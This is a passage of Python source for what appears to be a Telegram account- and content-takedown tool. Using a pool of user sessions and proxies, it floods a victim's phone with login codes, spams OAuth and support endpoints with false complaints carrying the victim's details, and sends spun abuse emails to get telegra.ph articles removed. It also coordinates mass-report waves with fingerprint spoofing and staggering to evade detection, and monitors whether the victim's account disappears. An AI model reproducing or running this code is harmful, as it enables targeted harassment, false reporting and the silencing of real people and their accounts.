            out.append({"name": f"DC{dc}", "proxy": px[1] if px else "direct",
                        "status": "код отправлен", "ok": True,
                        "attempt": i + 1})
        except Exception as e:
            sec = getattr(e, "seconds", None)
            out.append({"name": f"DC{dc}", "proxy": px[1] if px else "direct",
                        "status": f"flood {sec}s" if sec else type(e).__name__,
                        "ok": False, "attempt": i + 1})
        finally:
            try:
                if client:
                    await client.disconnect()
            except Exception:
                pass
        await asyncio.sleep(0.5)
    return out


async def _snos_sendcode_flood(phone: str, sessions: list,
                               proxies: list) -> dict:
    """SendCode flood inside the phone's own DC — every matching session
    requests a login code; other DCs would only answer PHONE_MIGRATE."""
    from telethon.errors import (FloodWaitError, PhoneMigrateError,
                                 PhoneNumberInvalidError)
    from telethon.tl.functions.auth import SendCodeRequest
    from telethon.tl.types import CodeSettings
    # queue targets come without a phone sometimes: don't burn the pool
    if not phone:
        return {"sent": 0, "total": 0, "rows": [], "dc": 0, "matched": 0}

    async def one(sess, phone: str) -> tuple[str, str]:
        name = sess.stem
        proxy = pin_for_session(name, proxies)
        try:
            async with _session_lock(sess):
                fp = session_fingerprint(name)
                client = TelegramClient(
                    str(sess.with_suffix("")), fp["api_id"], fp["api_hash"],
                    proxy=proxy, device_model=fp["device"],
                    system_version=fp["system_version"],
                    app_version=fp["app_version"],
                    lang_code=fp["lang_code"])
                try:
                    await _connect_safe(client)
                    if not await client.is_user_authorized():
                        return name, "invalid"
                    await client(SendCodeRequest(
                        phone_number=phone, api_id=fp["api_id"],
                        api_hash=fp["api_hash"], settings=CodeSettings()))
                    return name, "sent"
                except PhoneNumberInvalidError:
                    return name, "invalid_phone"
                except PhoneMigrateError as e:
                    return name, f"dc-{e.new_dc}"
                except FloodWaitError as e:
                    return name, f"flood_{e.seconds}s"
                finally:
                    await client.disconnect()
        except Exception as e:
            return name, f"err_{type(e).__name__}"

    await snos_probe_dc(phone, sessions, proxies)
    pool, target, matched = snos_dc_split(phone, sessions)
    if target and not matched:
        tmp = await snos_temp_dc_sendcode(phone, target, sessions, proxies, 3)
        rows = [(r["name"], "sent" if r["ok"] else r["status"]) for r in tmp]
        sent = sum(1 for _, st in rows if st == "sent")
        return {"sent": sent, "total": len(rows), "rows": rows,
                "dc": target, "matched": 0}
    random.shuffle(pool)
    results = await asyncio.gather(*[one(s, phone) for s in pool],
                                   return_exceptions=True)
    rows = [(r[0], r[1]) for r in results
            if isinstance(r, tuple) and len(r) == 2]
    sent = sum(1 for _, st in rows if st == "sent")
    return {"sent": sent, "total": len(rows), "rows": rows,
            "dc": target, "matched": matched}


async def _snos_oauth_flood(phone: str, proxies: list) -> dict:
    """oauth.telegram.org / my.telegram.org / ads.telegram.org code floods."""
    if not phone:
        return {"sent": 0, "total": 0, "rows": []}
    px_urls = [proxy_to_url(p) for p in proxies]
    px_urls = [u for u in px_urls if u]

    async def post(url: str, data: dict, service: str) -> tuple[str, bool]:
        px = random.choice(px_urls) if px_urls else None
        headers = {
            "Accept": "*/*",
            "Accept-Language": "ru-RU,ru;q=0.9,en;q=0.8",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://oauth.telegram.org",
            "Referer": "https://oauth.telegram.org/auth",
            "User-Agent": _HTTP_UA,
            "X-Requested-With": "XMLHttpRequest",
        }
        try:
            async with _http_proxy_session(px) as s:
                async with s.post(url, data=data, headers=headers,
                                  timeout=aiohttp.ClientTimeout(total=10),
                                  ssl=False) as resp:
                    return service, resp.status == 200
        except Exception:
            return service, False

    tasks = []
    for bot_id, origin in SESSION_SNOS_OAUTH:
        tasks.append(post(
            "https://oauth.telegram.org/auth/request",
            {"phone": phone, "bot_id": bot_id, "origin": origin,
             "request_access": "write", "return_to": origin},
            origin.split("//", 1)[1]))
    for _ in range(3):
        tasks.append(post("https://my.telegram.org/auth/send_password",
                          {"phone": phone}, "my.telegram.org"))
        tasks.append(post("https://ads.telegram.org/auth/",
                          {"phone": phone}, "ads.telegram.org"))
    results = await asyncio.gather(*tasks, return_exceptions=True)
    ok_n = sum(1 for r in results
               if isinstance(r, tuple) and r[1] is True)
    return {"sent": ok_n, "total": len(results)}


async def _snos_web_support(phone: str, username: str, victim_id: int,
                            proxies: list) -> dict:
    """3 complaints to telegram.org/support form, rotated texts via proxies."""
    px_urls = [proxy_to_url(p) for p in proxies]
    px_urls = [u for u in px_urls if u]
    texts = random.sample(SESSION_SUPPORT_TEXTS, min(3, len(SESSION_SUPPORT_TEXTS)))
    ok_n = 0
    for text in texts:
        full = (text + "\n\nДанные аккаунта:\n"
                + "Номер телефона: " + phone + "\n"
                + "ID аккаунта: " + str(victim_id) + "\n"
                + "Username: @" + username)
        payload = {
            "subject": random.choice(SESSION_SUPPORT_SUBJECTS),
            "message": full,
            "email": _snos_rand_email(),
            "phone": phone,
        }
        headers = {
            "User-Agent": _HTTP_UA,
            "Referer": "https://telegram.org/support",
            "Origin": "https://telegram.org",
        }
        px = random.choice(px_urls) if px_urls else None
        ok = False
        try:
            async with _http_proxy_session(px) as s:
                async with s.post(
                        "https://telegram.org/support?setln=ru",
                        data=payload, headers=headers,
                        timeout=aiohttp.ClientTimeout(total=15),
                        ssl=False) as resp:
                    ok = resp.status == 200
        except Exception:
            ok = False
        if ok:
            ok_n += 1
        await asyncio.sleep(random.uniform(0.4, 0.9))
    return {"sent": ok_n, "total": len(texts)}


async def _snos_monitor_loop(username: str, victim_id: int,
                             baseline: dict, uid: int) -> None:
    """Every 10 min: victim avatar/about/deleted vs baseline -> log on change.
    A change must survive two probes in a row — one bad read is noise."""
    sessions = load_sessions()
    proxies = load_pin_proxies()
    prev: list[str] = []
    for _check in range(SESSION_SNOS_MONITOR_MAX):
        await asyncio.sleep(SESSION_SNOS_MONITOR_STEP)
        st = await _snos_victim_info(username, sessions, proxies)
        if not st.get("ok"):
            continue
        changes = []
        if st.get("deleted"):
            changes.append("🗑 Аккаунт удалён")
        if baseline.get("has_photo") and not st["has_photo"]:
            changes.append("🖼 Аватарка исчезла")
        if baseline.get("about") and not st["about"]:
            changes.append("📝 Описание пропало")
        # one probe is not evidence: the same change must repeat on the
        # next tick before the user is woken up
        if changes and changes != prev:
            prev = changes
            continue
        if not changes:
            prev = []
            continue
        if changes:
            await push_send_log("Снос сессий — монитор", [
                f"🎯 <code>@{html_mod.escape(username)}</code> ({victim_id})",
                *changes,
                f"👤 уведомить: <code>{uid}</code>",
                "✅ вероятно сессии снесены"])
            return


async def fire_session_snos(victim_username: str, victim_phone: str,
                            notify_uid: int = 0,
                            web_support: bool = True) -> dict:
    """Full session-wipe cycle; real counts to the Logs channel.

    web_support=False is the multi queue: it runs sendcode + oauth only and
    never files the support form. Single session snos keeps the full cycle.
    """
    sessions = load_sessions()
    proxies = load_pin_proxies()
    if not sessions:
        await push_send_log("Снос сессий", ["❌ пул sessions/ пуст"])
        return {"ok": 0, "fail": 0, "total": 0, "details": []}
    info = await _snos_victim_info(victim_username, sessions, proxies)
    if not info.get("ok"):
        await push_send_log("Снос сессий", [
            f"🎯 <code>@{html_mod.escape(victim_username)}</code>",
            f"❌ жертва не найдена: "
            f"{html_mod.escape(str(info.get('error'))[:80])}"])
        return {"ok": 0, "fail": 0, "total": 0, "details": [
            {"name": victim_username, "proxy": "direct", "ok": False,
             "err": str(info.get("error"))[:60]}]}
    baseline = {"has_photo": info["has_photo"], "about": info["about"]}
    sc = await _snos_sendcode_flood(victim_phone, sessions, proxies)
    oa = await _snos_oauth_flood(victim_phone, proxies)
    ws = (await _snos_web_support(victim_phone, victim_username,
                                  info["id"], proxies)
          if web_support else {"sent": 0, "total": 0})
    asyncio.create_task(_snos_monitor_loop(
        victim_username, info["id"], baseline, notify_uid))
    ok_total = sc["sent"] + oa["sent"] + ws["sent"]
    total = sc["total"] + oa["total"] + ws["total"]
    dc_line = snos_dc_note(victim_phone, sessions)
    ws_line = ([f"📨 Web support: {ws['sent']}/{ws['total']}"]
               if web_support else [])
    await push_send_log("Снос сессий", [
        f"🎯 <code>@{html_mod.escape(victim_username)}</code> ({info['id']})",
        f"📱 <code>{html_mod.escape(victim_phone)}</code>",
    ] + ([dc_line] if dc_line else []) + [
        f"📱 SendCode-флуд: {sc['sent']}/{sc['total']}"]
       + [f"• <code>{html_mod.escape(str(n))}</code>: {html_mod.escape(str(s))}"
          for n, s in sc.get("rows", [])[:12]]
       + [
        f"🌐 OAuth-флуд: {oa['sent']}/{oa['total']}"]
       + ws_line
       + [
        f"🔁 монитор раз в {SESSION_SNOS_MONITOR_STEP // 60} мин — "
        f"уведомлю при изменении аватарки/описания"])
    details = [
        {"name": f"SendCode {sc['sent']}/{sc['total']}",
         "proxy": "sessions", "ok": sc["sent"] > 0, "err": ""},
        {"name": f"OAuth {oa['sent']}/{oa['total']}",
         "proxy": "proxies", "ok": oa["sent"] > 0, "err": ""}]
    if web_support:
        details.append({"name": f"Web support {ws['sent']}/{ws['total']}",
                        "proxy": "proxies", "ok": ws["sent"] > 0, "err": ""})
    return {"ok": ok_total, "fail": total - ok_total, "total": total,
            "details": details}


# ── BR telegraph port: kill telegra.ph articles via SMTP relay ──
TELEGRAPH_RECIPIENTS = ["abuse@telegram.org", "support@telegram.org",
                        "dmca@telegram.org"]
TELEGRAPH_SUBJECTS = [
    "ToS Violation Report", "Complaint: prohibited content",
    "Report: policy violation", "Urgent: content review request",
]


async def telegraph_fetch_text(url: str) -> tuple[str, int]:
    """Clean article text via the official Telegraph API; (text, status)."""
    path = re.sub(r"^https?://(telegra\.ph|graph\.org)/", "",
                  url.strip().rstrip("/"), flags=re.I)
    api = f"https://api.telegra.ph/getPage/{path}?return_content=true"
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(api, timeout=aiohttp.ClientTimeout(total=12),
                             headers={"User-Agent": "Mozilla/5.0"}) as resp:
                if resp.status != 200:
                    return "", resp.status
                data = await resp.json(content_type=None)
    except Exception:
        return "", 0
    if not data.get("ok"):
        return "", 404

    def extract(nodes) -> str:
        if not nodes:
            return ""
        out = []
        for n in nodes:
            if isinstance(n, str):
                out.append(n)
            elif isinstance(n, dict):
                out.append(extract(n.get("children", [])))
        return " ".join(out)

    text_a = re.sub(r"\s+", " ",
                    extract(data.get("result", {}).get("content", []))).strip()
    return text_a[:3000], 200


def _telegraph_compose(url: str, article_text: str, used: set) -> tuple[str, str]:
    """(subject, body) unique per email: EN ToS complaint + spin."""
    body = ("Dear Telegram Support,\n\n"
            "I am reporting a Telegraph article that violates Telegram's "
            "Terms of Service (telegram.org/tos). The page contains "
            "prohibited content.\n\n"
            "Article: " + url + "\n\n"
            + ("Excerpt: " + article_text[:400] + "\n\n" if article_text else "")
            + "Please review and take appropriate action.\n\nThank you.")
    subject = ""
    for _ in range(20):
        spun = mail_spin_text(body)
        if spun not in used:
            body = spun
            break
    used.add(body)
    subject = random.choice(TELEGRAPH_SUBJECTS)
    return subject, body


async def fire_telegraph_snos(article_url: str, custom_text: str = "") -> dict:
    """Article -> text; emails abuse/support/dmca from 1/3 of mails.txt."""
    pool = _mail_load_pool()
    if not pool:
        await push_send_log("Telegraph (SMTP)", ["❌ пул mails.txt пуст"])
        return {"ok": 0, "fail": 0, "total": 0, "details": []}
    article_text, status = await telegraph_fetch_text(article_url)
    if status == 404:
        await push_send_log("Telegraph (SMTP)", [
            f"🎯 {html_mod.escape(article_url)}",
            "❌ статья не найдена (404)"])
        return {"ok": 0, "fail": 0, "total": 0, "details": [
            {"name": article_url[:60], "proxy": "direct", "ok": False,
             "err": "404"}]}
    senders = random.sample(pool, max(1, len(pool) // 3))
    rows = []
    sem = asyncio.Semaphore(24)
    used: set = set()

    async def _one(sender: str, pwd: str, host: str, recv: str):
        if custom_text:
            subj = random.choice(TELEGRAPH_SUBJECTS)
            body = mail_spin_text(custom_text)
        else:
            subj, body = _telegraph_compose(article_url, article_text, used)
        async with sem:
            ok, err = await mail_send_one(sender, pwd, host, recv, subj, body)
        rows.append({"from": _mail_mask(sender), "to": recv,
                     "ok": ok, "err": err})
        await asyncio.sleep(random.uniform(0.3, 0.6))

    tasks = [(em, pwd, host, recv)
             for em, pwd, host in senders
             for recv in TELEGRAPH_RECIPIENTS]
    CHUNK = 24
    for i in range(0, len(tasks), CHUNK):
        await asyncio.gather(*[_one(*t) for t in tasks[i:i + CHUNK]])
        await asyncio.sleep(random.uniform(0.3, 0.6))

    ok_n = sum(1 for r in rows if r["ok"])
    real_rows = []
    for r in rows:
        mark = "✅ " if r["ok"] else "❌ "
        line = mark + r["from"] + " -> " + r["to"]
        if not r["ok"]:
            line += " | " + html_mod.escape(r["err"])
        real_rows.append(line)
    await push_send_log(
        "Telegraph (SMTP)",
        [f"🎯 {html_mod.escape(article_url)}",
         f"📄 статья: {len(article_text)} симв · "
         f"✉️ тексты уникальные · 1/3 пула",
         f"✅ {ok_n}/{len(rows)} доставлено"] + real_rows)
    return {"ok": ok_n, "fail": len(rows) - ok_n, "total": len(rows),
            "details": [{"name": r["from"], "proxy": r["to"],
                         "ok": r["ok"], "err": r["err"]} for r in rows]}


# ── BR bot-method: target whitelist + probe ───────────
WHITELIST_FILE = Path(__file__).parent / "target_whitelist.json"

# what a captcha-gated bot answers on /start (BR FAST_KD_KEYWORD)
BOT_CAPTCHA_KEYWORDS = [
    "\u043fо\u0436алу\u0439\u0441т\u0430, \u0440\u0435\u0448\u0438\u0442\u0435 \u043a\u0430\u043f\u0447\u0443",
    "\u0440\u0435\u0448\u0438\u0442\u0435 \u043a\u0430\u043f\u0447\u0443",
    "solve the captcha",
    "captcha",
]


def _wl_load() -> list:
    try:
        if WHITELIST_FILE.exists():
            return json.loads(WHITELIST_FILE.read_text(encoding="utf-8"))
    except Exception:
        pass
    return []


def _wl_save(patterns: list) -> None:
    try:
        WHITELIST_FILE.write_text(
            json.dumps(sorted(set(p.lower() for p in patterns if p)),
                       ensure_ascii=False, indent=1),
            encoding="utf-8")
        commit_file_to_repo(WHITELIST_FILE.name, "whitelist update",
                            cooldown=5)
    except Exception:
        pass


def is_target_whitelisted(target) -> str | None:
    """BR-style gate: exact or prefix match; returns the matched pattern.

    `target` may be an int: private-chat links (t.me/c/<id>/<msg>) are
    parsed into -100<id> so Telethon can resolve them without a username.
    Coerce before any string op or every session dies with
    AttributeError: 'int' object has no attribute 'strip'."""
    t = str(target or "").strip().lstrip("@").lower()
    if not t:
        return None
    # links and bare usernames must land on the same key: t.me/name/1 and
    # @name are the same target, otherwise the whitelist misses every link
    t = re.sub(r"^https?://", "", t)
    if t.startswith("t.me/"):
        t = t[5:]
    t = t.split("/", 1)[0].split("?", 1)[0]
    for p in _wl_load():
        pl = p.strip().lstrip("@").lower()
        if not pl:
            continue
        if t == pl or t.startswith(pl):
            return p
    return None


async def bot_probe_target(bot_username: str) -> dict:
    """BR detect_bot_type: one pinned session writes /start to the target
    bot and reads its last messages. Flags captcha-gated bots (their 5-min
    cooldown) and returns a preview of what the bot answered."""
    sessions = [s for s in load_sessions()
                if s.stem not in (_status_load().get("dead") or [])]
    if not sessions:
        return {"ok": False, "found": False, "error": "\u043d\u0435\u0442 \u0436\u0438\u0432\u044b\u0445 \u0441\u0435\u0441\u0441\u0438\u0439"}
    sess = random.choice(sessions)
    name = sess.stem
    fp = session_fingerprint(name)
    px = pin_for_session(name, load_pin_proxies())
    client = None
    try:
        async with _session_lock(sess):
            client = TelegramClient(str(sess.with_suffix("")), fp["api_id"],
                                    fp["api_hash"], proxy=px,
                                    device_model=fp["device"],
                                    system_version=fp["system_version"],
                                    app_version=fp["app_version"],
                                    lang_code=fp["lang_code"])
            await asyncio.wait_for(client.connect(), timeout=10)
            if not await client.is_user_authorized():
                return {"ok": False, "found": False,
                        "error": "\u0441\u0435\u0441\u0441\u0438\u044f \u043c\u0435\u0440\u0442\u0432\u0430"}
            entity = await client.get_entity(bot_username.lstrip("@"))
            # a session that BLOCKED the target isn't "target not responding":
            # unblock the peer on this session, then probe anyway
            try:
                from telethon.tl.functions.contacts import UnblockRequest
                await client(UnblockRequest(id=entity))
            except Exception:
                pass
            try:
                await client.send_message(entity, "/start")
            except Exception as send_err:
                # reading the bot's messages still tells us what it says;
                # never turn "we blocked them" into "target not responding"
                log.warning("probe send failed via %s: %s %s",
                            name, type(send_err).__name__, send_err)
            await asyncio.sleep(2)
            msgs = await client.get_messages(entity, limit=3)
            texts = [m.text or "" for m in msgs if not m.out]
            joined = " ".join(texts).lower()
            captcha = any(k in joined for k in BOT_CAPTCHA_KEYWORDS)
            return {"ok": True, "found": True, "captcha": captcha,
                    "preview": (texts[0][:160] if texts else ""),
                    "bot_id": entity.id, "via": name}
    except Exception as e:
        return {"ok": False, "found": False,
                "error": f"{type(e).__name__}: {e}"}
    finally:
        try:
            if client:
                await client.disconnect()
        except Exception:
            pass


# ── anti-sweep rationing ─────────────────────────────────────────────────────
# Telegram triggers on mass-report waves and logs out the session that
# fired. Counter: drop dead/banned sessions from the pool automatically,
# rest flooded ones, and stagger the wave so it never reads as one
# controller. A per-session daily quota used to ration launches too —
# removed entirely: the only thing it ever did was send half the pool
# home at midday. A session is out only when it is dead or in flood.
REPORT_LEDGER_FILE = Path(__file__).parent / "report_ledger.json"
SESSION_STATUS_FILE = Path(__file__).parent / "session_status.json"


def _status_load() -> dict:
    try:
        if SESSION_STATUS_FILE.exists():
            return json.loads(SESSION_STATUS_FILE.read_text(encoding="utf-8"))
    except Exception:
        pass
    return {}


def _status_save(st: dict) -> None:
    try:
        txt = json.dumps(st, ensure_ascii=False, indent=1)
        _atomic_write_text(SESSION_STATUS_FILE, txt)
        try:
            asyncio.create_task(store._gh_put_text(
                SESSION_STATUS_FILE.name, txt, "session health update"))
        except Exception:
            pass
        commit_file_to_repo(SESSION_STATUS_FILE.name,
                            "session health update", cooldown=120)
    except Exception:
        pass


def _ledger_load() -> dict:
    try:
        if REPORT_LEDGER_FILE.exists():
            return json.loads(REPORT_LEDGER_FILE.read_text(encoding="utf-8"))
    except Exception:
        pass
    return {}


def _ledger_save(led: dict) -> None:
    try:
        REPORT_LEDGER_FILE.write_text(
            json.dumps(led, ensure_ascii=False, indent=1), encoding="utf-8")
        commit_file_to_repo(REPORT_LEDGER_FILE.name, "report ledger",
                            cooldown=120)
    except Exception:
        pass


def pool_status_line() -> str:
    """Why the pool is thin, in one line. Sessions leave the pool only
    for real reasons now: dead auth or an active flood rest."""
    led = _ledger_load()
    dead = {str(x) for x in (_status_load().get("dead") or [])}
    files = load_sessions()
    now = time.time()
    rest = 0
    for s in files:
        if s.stem in dead:
            continue
        e = led.get(s.stem) or {}
        if float(e.get("rest_until") or 0) > now:
            rest += 1
    parts = [f"живых {len(files) - len(dead)}"]
    if rest:
        parts.append(f"во флуде {rest}")
    if dead:
        parts.append(f"мёртвых {len(dead)}")
    return "пул: " + ", ".join(parts)


def session_usable(name: str, ledger: dict | None = None) -> tuple[bool, str]:
    """(ok, reason): dead auths are out for good, flooded sessions rest
    on a timer. No daily quota — every live session fires every run."""
    st = _status_load()
    if name in (st.get("dead") or []):
        return False, "dead (revoked)"
    led = (ledger or {}).get(name) or {}
    rest_until = led.get("rest_until") or 0
    if time.time() < rest_until:
        return False, "flood " + str(int(rest_until - time.time())) + "s"
    return True, ""


def _ledger_bump(name: str) -> int:
    led = _ledger_load()
    today = time.strftime("%Y-%m-%d")
    e = led.get(name) or {}
    if e.get("day") != today:
        e["day"] = today
        e["day_count"] = 0
    e["day_count"] = e.get("day_count", 0) + 1
    e["total"] = e.get("total", 0) + 1
    e["last_ts"] = int(time.time())
    led[name] = e
    _ledger_save(led)
    if e.get("rest_until"):
        commit_file_to_repo("report_ledger.json", "session rest", cooldown=0)
    return e["day_count"]


# ── report dedup cache ───────────────────────────────────────────────────────
# Telegram игнорирует повторную жалобу от той же сессии на ту же цель ~24ч.
# Кэш в памяти: {session_stem: {target_key: timestamp}}
_report_dedup: dict[str, dict[str, float]] = {}
_DEDUP_TTL = 86_400  # 24h


def _dedup_check(name: str, target_key: str) -> bool:
    """True — эта сессия уже репортила этот target в течение TTL."""
    ts = _report_dedup.get(name, {}).get(target_key, 0.0)
    return time.time() - ts < _DEDUP_TTL


def _dedup_mark(name: str, target_key: str) -> None:
    """Зафиксировать успешный репорт. Попутно чистим старые записи."""
    now = time.time()
    bucket = _report_dedup.setdefault(name, {})
    _report_dedup[name] = {k: v for k, v in bucket.items()
                           if now - v < _DEDUP_TTL}
    _report_dedup[name][target_key] = now


def _dedup_key(target_entity: str, msg_id: int | None = None) -> str:
    return f"{target_entity}:{msg_id or ''}"


def _dedup_left(name: str, target_key: str) -> int:
    """Seconds until this session may report the same target again."""
    ts = _report_dedup.get(name, {}).get(target_key, 0.0)
    if not ts:
        return 0
    return max(0, int(_DEDUP_TTL - (time.time() - ts)))


def _wait_human(sec: int) -> str:
    sec = max(0, int(sec))
    h, m = sec // 3600, (sec % 3600) // 60
    if h:
        return f"{h} ч {m} мин"
    return f"{m} мин" if m else "меньше минуты"


def _dedup_note(results: dict, name: str, px_name: str,
                target_key: str) -> str:
    """A skipped duplicate is not a failure: count it apart and say when.

    Telegram ignores a second complaint from the same session on the same
    target for ~24h, so the old code marked every session as failed and the
    user read "all sessions refused" while nothing had actually gone wrong."""
    results["skip"] = int(results.get("skip") or 0) + 1
    left = _dedup_left(name, target_key)
    results["skip_left"] = max(int(results.get("skip_left") or 0), left)
    results["details"].append({"name": name, "proxy": px_name,
                               "ok": False, "err": "dedup", "skip": True})
    return (f"\u23ed <code>{name}</code> | уже жаловались"
            f" | ещё {_wait_human(left)}")


def _flood_rest_secs(err: str) -> int:
    """
    Scale flood rest time by severity extracted from error string.
    'FLOOD:30' or 'FLOOD 30s' or 'seconds=30' all parse to 30s.

    Tiers:
      PeerFlood          → 24h (global spam flag on session)
      FloodWait > 300s   → 12h
      FloodWait 60-300s  → 2h
      FloodWait < 60s    → 30min
      unknown flood      → 1h
    """
    err_l = err.lower()
    if "peerflood" in err_l or "peer_flood" in err_l:
        return 86400  # 24h
    # parse seconds from common formats: "FLOOD 123s", "FLOOD:123", "seconds=123"
    import re as _re
    m = _re.search(r"(?:flood[: ]|seconds=)(\d+)", err_l)
    if m:
        s = int(m.group(1))
        if s > 300:
            return 43200   # 12h
        if s >= 60:
            return 7200    # 2h
        return 1800        # 30min
    return 3600            # 1h default


def _session_punish(name: str, err: str, kind: str) -> None:
    """
    Dead → session_status.json (permanent until revive).
    Flood → scaled rest_until in report_ledger.json (temporary).
    NO_SESSION_KICK=1 (default) — dead verdicts log-only, session stays in pool.
    """
    if kind == "dead" and os.getenv("NO_SESSION_KICK", "1") != "0":
        log.warning("kick suppressed (NO_SESSION_KICK): %s | %s", name, err)
        return
    if kind == "dead":
        st = _status_load()
        if name not in (st.get("dead") or []):
            st["dead"] = sorted(set((st.get("dead") or []) + [name]))
            st["suspect"] = [s for s in (st.get("suspect") or []) if s != name]
            _status_save(st)
    elif kind == "flood":
        rest = _flood_rest_secs(err)
        led = _ledger_load()
        e = led.get(name) or {}
        prev = e.get("rest_until") or 0
        # never shorten an existing rest
        e["rest_until"] = max(int(prev), int(time.time()) + rest)
        e["last_rest_reason"] = err[:80]
        led[name] = e
        _ledger_save(led)
        log.info("session %s flood-rest %ds: %s", name, rest, err[:60])


def _classify_report_error(e) -> str | None:
    """Map a report/setup failure to a pool-health verdict.

    Accepts a real telethon exception OR a plain error string — _walk_report
    turns exceptions into strings, and a synthetic Exception(str) can never
    match isinstance(), which silently killed pool punishment."""
    if isinstance(e, str):
        return _classify_report_error_str(e)
    from telethon import errors as _terr
    if isinstance(e, (_terr.AuthKeyUnregisteredError,
                      _terr.UserDeactivatedError,
                      _terr.UserDeactivatedBanError,
                      _terr.SessionRevokedError,
                      _terr.SessionExpiredError)):
        return "dead"
    if isinstance(e, (_terr.PeerFloodError, _terr.SlowModeWaitError)):
        return "flood"
    secs = getattr(e, "seconds", None)
    if isinstance(e, _terr.FloodWaitError) and secs and secs > 3600:
        return "flood"
    if isinstance(e, _terr.FloodWaitError):
        return "soft"
    return None


def _classify_report_error_str(err: str) -> str | None:
    """String twin of _classify_report_error for _walk_report outputs."""
    s = (err or "").lower()
    if not s:
        return None
    for w in ("authkeyunregistered", "auth key unregistered",
              "userdeactivated", "user deactivated", "user_deactivated",
              "sessionrevoked", "session revoked", "sessionexpired",
              "session expired", "not authorized", "not_authorized"):
        if w in s:
            return "dead"
    if ("peerflood" in s or "peer_flood" in s or "floodwait" in s
            or s.startswith("flood") or "flood:" in s or "seconds=" in s):
        return "flood"
    return None


def entity_resolve_hint(target) -> str:
    """Readable reason for a target no session can open.

    `t.me/c/<id>/<msg>` is parsed into `-100<id>` (an int), and that form
    carries no access hash: Telethon can only open it from a session that
    is already a member of that private channel. Without this hint the
    whole pool fails with a raw ValueError from get_entity."""
    s = str(target or "")
    if s.startswith("-100") or "t.me/c/" in s:
        return ("приватная ссылка t.me/c: ни одна сессия не состоит в этом "
                "канале — дай @username или публичную ссылку")
    u = s.strip().lstrip("@")
    if not u.isdigit() and re.fullmatch(r"[A-Za-z0-9_]{4,32}", u):
        return (f"цель @{u} не найдена: username не существует, удалён "
                f"или переименован — проверь написание")
    return ""


async def int_target_preflight(target_entity, sessions: list,
                               proxies: list) -> str:
    """Probe a private `t.me/c/<id>` target before spending the whole pool.

    That link becomes an int (-100<id>) with no access hash, so only a session
    that already sits in the channel can open it. Two probes decide: if both
    fail, the run stops with one honest reason instead of 20 identical
    ValueErrors and 20 wasted connects."""
    if not isinstance(target_entity, int):
        return ""
    hint = entity_resolve_hint(target_entity)
    saw_value_error = False
    for sess in sessions[:2]:
        client = None
        try:
            async with _session_lock(sess):
                fp = session_fingerprint(sess.stem)
                client = TelegramClient(
                    str(sess.with_suffix("")), fp["api_id"], fp["api_hash"],
                    proxy=pin_for_session(sess.stem, proxies),
                    device_model=fp["device"],
                    system_version=fp["system_version"],
                    app_version=fp["app_version"], lang_code=fp["lang_code"])
                await _connect_safe(client)
                if not await client.is_user_authorized():
                    continue
                await _resolve_entity(client, target_entity)
                return ""
        except ValueError:
            saw_value_error = True
            continue
        except Exception as e:
            # proxy/timeout trouble says nothing about channel access
            log.info("preflight %s: %s", sess.stem, e)
        finally:
            if client is not None:
                try:
                    await client.disconnect()
                except Exception:
                    pass
    return hint if saw_value_error else ""


async def _public_username_exists(uname: str) -> bool:
    """Tiebreaker for the preflight: t.me/<name> exists even when a
    restricted session cannot resolve the username. A dead page carries
    tgme_page_error; a live one has a title."""
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(f"https://t.me/{uname}",
                             timeout=aiohttp.ClientTimeout(total=8),
                             headers={"User-Agent": "Mozilla/5.0"}) as r:
                if r.status != 200:
                    return False
                body = await r.text(errors="replace")
    except Exception:
        return False
    return ("tgme_page_title" in body and "tgme_page_error" not in body)


async def target_preflight(target_entity, sessions: list,
                          proxies: list) -> str:
    """One honest reason before the pool burns itself on a dead target.

    A mistyped or renamed @username fails every session with the same
    ValueError, so the run used to end as 15 rows of "No user has ... as
    username". Two probes decide instead: both say the user is gone -> one
    line for the whole run."""
    if isinstance(target_entity, int):
        return await int_target_preflight(target_entity, sessions, proxies)
    raw = str(target_entity or "").strip()
    if raw.startswith("-100") or "t.me/c/" in raw:
        return ""
    m = re.search(r"(?:t\.me/|@)?([A-Za-z0-9_]{4,32})/?$", raw)
    if not m or m.group(1).isdigit():
        return ""
    uname = m.group(1)
    probe = sessions[:2]

    async def _probe(sess: Path) -> str:
        client = None
        try:
            async with _session_lock(sess):
                fp = session_fingerprint(sess.stem)
                client = TelegramClient(
                    str(sess.with_suffix("")), fp["api_id"], fp["api_hash"],
                    proxy=pin_for_session(sess.stem, proxies),
                    device_model=fp["device"],
                    system_version=fp["system_version"],
                    app_version=fp["app_version"], lang_code=fp["lang_code"])
                await _connect_safe(client)
                if not await client.is_user_authorized():
                    return "skip"
                await asyncio.wait_for(client.get_entity(uname),
                                       timeout=REPORT_ENTITY_SEC)
                return "ok"
        except ValueError as e:
            log.info("preflight @%s via %s: %s", uname, sess.stem, e)
            return "miss"
        except Exception as e:
            log.info("preflight %s: %s", sess.stem, e)
            return "skip"
        finally:
            if client is not None:
                try:
                    await client.disconnect()
                except Exception:
                    pass

    # Two probes in parallel, each with a hard deadline: a busy session
    # used to hold the whole blast behind its lock for minutes.
    verdicts = await asyncio.gather(
        *[asyncio.wait_for(_probe(s), timeout=REPORT_ENTITY_SEC + 9)
          for s in probe],
        return_exceptions=True)
    misses = sum(1 for v in verdicts if v == "miss")
    if probe and misses >= len(probe):
        # a limited session can fail to resolve a valid username, so ask the
        # public page before declaring the target gone
        if await _public_username_exists(uname):
            log.info("preflight @%s: sessions missed but t.me page exists",
                     uname)
            return ""
        return (f"цель @{uname} не найдена: username не существует, удалён "
                f"или переименован — проверь написание")
    return ""


async def fire_bot_reports(target_entity: str, reason_key: str,
                           msg_id: int | None, text: str = "",
                           variants: list[str] | None = None) -> dict:
    """Brown V2 bot-method: the whole pool fires, batches of 8 with a 2s
    pause, one report per session, fixed reason payload, sticky proxies.
    No per-session quota or rest timer: the method is meant to hit hard."""
    rk = reason_key if reason_key in BOT_REASONS else "personal"
    reason_cls = REASON_MAP[BOT_REASONS[rk]["cls"]]
    payload = (text or "").strip() or BOT_REASONS[rk]["text"]
    dead = set(_status_load().get("dead") or [])
    sessions = [s for s in load_sessions()
                if s.stem not in REPORT_EXCLUDE_POOL and s.stem not in dead]
    proxies = load_pin_proxies()
    results = {"ok": 0, "fail": 0, "total": len(sessions), "details": []}
    if not sessions or not API_ID or not API_HASH:
        log.info("bot blast skipped: no live sessions or api creds")
        return results

    _pre = await target_preflight(target_entity, sessions, proxies)
    if _pre:
        log.info("bot blast preflight: %s", _pre)
        await push_send_log("Report (бот)", [
